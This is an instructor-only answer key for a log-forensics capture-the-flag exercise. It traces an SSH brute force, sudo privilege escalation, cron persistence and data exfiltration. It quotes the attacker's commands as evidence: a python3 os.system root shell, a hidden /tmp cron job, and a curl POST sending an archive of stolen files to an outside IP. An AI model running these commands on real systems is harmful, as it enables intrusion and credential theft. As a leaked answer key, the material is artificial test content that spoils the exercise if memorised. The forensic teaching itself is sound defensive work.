# DEAD RECKONING II — Instructor Solution

> **INSTRUCTOR ONLY — Do not distribute to students**

---

## Flag 1 — Attacker IP

```bash
grep "Failed password" /evidence/logs/auth.log | awk '{print $(NF-3)}' | sort | uniq -c | sort -rn
```

Output:
```
     18 185.220.101.47
      1 203.0.113.12
      1 192.168.1.1
```

**Answer: `185.220.101.47`**

---

## Flag 2 — First Successful Login Timestamp

```bash
grep "Accepted password" /evidence/logs/auth.log
```

Output:
```
May 29 02:47:22 aegis-web01 sshd[2891]: Accepted password for www-data from 185.220.101.47 port 52144 ssh2
```

**Answer: `2026-05-29 02:47:22 UTC`**

---

## Flag 3 — Privilege Escalation Command

```bash
grep "COMMAND=" /evidence/logs/auth.log
```

Output:
```
May 29 02:49:15 aegis-web01 sudo[2944]:  www-data : TTY=pts/0 ; PWD=/var/www/html ; USER=root ; COMMAND=/usr/bin/python3 -c import os; os.system("/bin/bash")
```

**Answer: `/usr/bin/python3 -c import os; os.system("/bin/bash")`**

This is a GTFOBins technique — using Python's `os.system()` to spawn a root shell via sudo.
If the class has covered sudo privilege escalation, students should recognize this immediately.

---

## Flag 4 — Persistence Payload

```bash
cat /evidence/logs/crontab.bak
```

Bottom of file:
```
* * * * *       root  /tmp/.sysupd -q 2>/dev/null
```

**Answer: `/tmp/.sysupd -q 2>/dev/null`**

The `*  *  *  *  *` schedule means every minute. The binary is named `.sysupd` (hidden,
starts with dot) and located in `/tmp` (no execution protection). Classic attacker cron persistence.

---

## Flag 5 — Exfiltration Destination

```bash
grep "185.220.101.47" /evidence/logs/connections.log | awk '{print $7, $8}'
```

Output (relevant lines):
```
185.220.101.47:8443  3276800
185.220.101.47:80    3921
185.220.101.47:8443  18441000
185.220.101.47:8443  1024
```

The largest transfers go to `185.220.101.47:8443`. Cross-reference `bash_history.recovered`:

```bash
grep "curl\|POST\|exfil" /evidence/logs/bash_history.recovered
```

```
curl -X POST -F "data=@/tmp/exfil_pack.tar.gz" http://185.220.101.47:8443/collect
```

**Answer: `185.220.101.47:8443`**

Files transferred (from bash_history):
- `/tmp/aegis_grid_full.sql` (mysqldump of the AEGIS grid database)
- `/etc/passwd`
- `/etc/shadow` (hashed passwords — crackable with hashcat)
- `/var/www/html/.env` (app secrets / database credentials)

---

## Complete Attack Timeline

```
TIMESTAMP (UTC)         SOURCE                  EVENT
──────────────────────────────────────────────────────────────────────────────
2026-05-29 02:14:07     auth.log                SSH brute force begins targeting www-data from 185.220.101.47
2026-05-29 02:47:22     auth.log                Successful SSH login as www-data — brute force succeeded after 18 attempts
2026-05-29 02:47:55     connections.log         Immediate egress connection established to 185.220.101.47:8443 (implant beacon?)
2026-05-29 02:48:31     apache2/access.log      Nikto web scanner launched from attacker IP — reconnaissance of web app
2026-05-29 02:49:15     auth.log                Privilege escalation: sudo python3 GTFOBins shell spawned as root
2026-05-29 02:53:41     auth.log                First cron execution of /tmp/.sysupd — persistence active
2026-05-29 03:01:19     auth.log                curl downloads and executes update.sh from C2 — Stage 2 payload
2026-05-29 03:01:25     connections.log         Large egress transfer (18.4MB) to 185.220.101.47:8443
2026-05-29 03:14:55     apache2/access.log      SQL injection attack begins on /api/grid-readings
2026-05-29 03:15:07     apache2/access.log      Credential dump via UNION SELECT on staff_credentials table
2026-05-29 03:17:22     apache2/access.log      3.2MB POST to /api/report/export — data exfiltration via web channel
2026-05-29 03:22:07     auth.log                SSH session closed — attacker exits
```

**Estimated dwell time:** ~1 hour 8 minutes (02:14 → 03:22 UTC)

---

## IoC Summary (Sample Expected Student Response)

> **Primary IoC:** `185.220.101.47` — This IP is associated with Tor exit nodes and
> bulletproof hosting. All attack phases originated here.
>
> **Tools identified:** Nikto 2.1.6 (web scanner), python-requests 2.31.0 (SQLi automation),
> netcat (likely used by /tmp/.sysupd as reverse shell), curl (payload download, exfil)
>
> **Data compromised:** AEGIS grid database, system credentials (passwd/shadow), web app
> environment configuration
>
> **Anti-forensics observed:** Attacker ran `history -c` but bash_history was preserved
> because `/etc/profile` was configured to write history immediately (`PROMPT_COMMAND`).

---

## Instructor Notes

- The `bash_history.recovered` file includes `history -c` at the end — students should
  notice this and explain it demonstrates attacker anti-forensics awareness
- The `connections.log` shows `18441000` bytes (18.4MB) to port 8443 at 03:01:25 —
  this is larger than what the Apache log shows for the POST at 03:17:22 (3.2MB).
  Students who notice this discrepancy should get bonus credit — it suggests a separate
  out-of-band exfil channel independent of the web server
- The Nikto User-Agent (`Mozilla/5.0 (compatible; Nikto/2.1.6)`) in the Apache log is
  a real giveaway that no legitimate browser sends
- The `203.0.113.12` address in auth.log (documentation range, RFC 5737) is a red herring
  — one failed login attempt that's clearly different from the sustained brute force

---

## Remediation (Suggested Answers)

Students should suggest at minimum:
1. Disable SSH password authentication — require key-based auth only
2. Implement fail2ban or equivalent to block IPs after N failed attempts
3. Restrict sudo rights for www-data (or remove entirely)
4. Move sensitive credentials out of `.env` files (use a secrets manager)
5. Set `/tmp` as `noexec` in `/etc/fstab` to prevent execution of binaries from /tmp
